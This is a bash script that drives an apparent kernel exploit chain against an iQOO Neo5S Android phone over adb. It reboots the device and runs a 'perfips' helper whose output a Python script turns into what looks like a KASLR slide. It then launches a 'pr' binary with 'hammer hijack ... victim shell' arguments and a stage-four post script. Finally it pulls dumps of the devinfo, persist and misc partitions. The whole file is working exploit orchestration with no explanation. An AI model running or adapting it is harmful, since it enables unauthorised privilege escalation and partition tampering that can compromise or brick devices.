#!/bin/bash
export MSYS_NO_PATHCONV=1
ADB="D:/Data/SDK/Android/platform-tools/adb.exe"
W="D:/Data/Work/Project/IQOO-Neo5S/ghostlock"
cd "$W" || exit 1
"$ADB" reboot; sleep 50
for i in $(seq 1 40); do "$ADB" devices 2>/dev/null | grep -q "device$" && { echo "adb back after $i"; break; }; sleep 3; done
for i in $(seq 1 60); do B=$("$ADB" shell getprop sys.boot_completed 2>/dev/null | tr -d '\r'); [ "$B" = "1" ] && { echo "booted $i"; break; }; sleep 3; done
for i in $(seq 1 40); do L=$("$ADB" shell cat /proc/loadavg 2>/dev/null | awk '{print int($1)}'); echo "load $i=$L"; if [ -n "$L" ] && [ "$L" -lt 10 ]; then echo LOADOK; break; fi; sleep 5; done
"$ADB" push build/perfips /data/local/tmp/perfips 2>&1
"$ADB" shell 'chmod 755 /data/local/tmp/perfips; rm -f /data/local/tmp/ips6.txt; /data/local/tmp/perfips 15 173 > /data/local/tmp/ips6.txt'
"$ADB" pull /data/local/tmp/ips6.txt "$W/ips6.txt" 2>&1 | tail -1
SLIDE=$(python "$W/slide_neo5s.py" "$W/ips6.txt" 2>&1 | tail -1)
S=$(echo "$SLIDE" | grep -oE 'SLIDE [0-9a-f]+' | awk '{print $2}')
echo "SLIDE=$S"; if [ -z "$S" ]; then echo NOSLIDE; exit 2; fi
"$ADB" push build/prbin /data/local/tmp/pr 2>&1
"$ADB" push stage4post.sh /data/local/tmp/stage4post.sh 2>&1
"$ADB" shell "chmod 755 /data/local/tmp/pr /data/local/tmp/stage4post.sh; rm -f /data/local/tmp/pr.log /data/local/tmp/stage4.log; /data/local/tmp/pr $S hammer hijack shape2 sen victim shell ph2=0 ncopy5 shots=25 maxr=8 nph=7 rounds=200 wcpu=6 mcpu=0 kids post=/data/local/tmp/stage4post.sh"
echo "PR RC=$?"
"$ADB" wait-for-device; sleep 5
"$ADB" shell 'cat /data/local/tmp/stage4.log 2>&1; echo "---prtail---"; tail -6 /data/local/tmp/pr.log' 2>&1
for f in devinfo_now.bin persist_head.bin misc.bin; do "$ADB" pull /data/local/tmp/$f "$W/$f" 2>&1 | tail -1; done
echo done
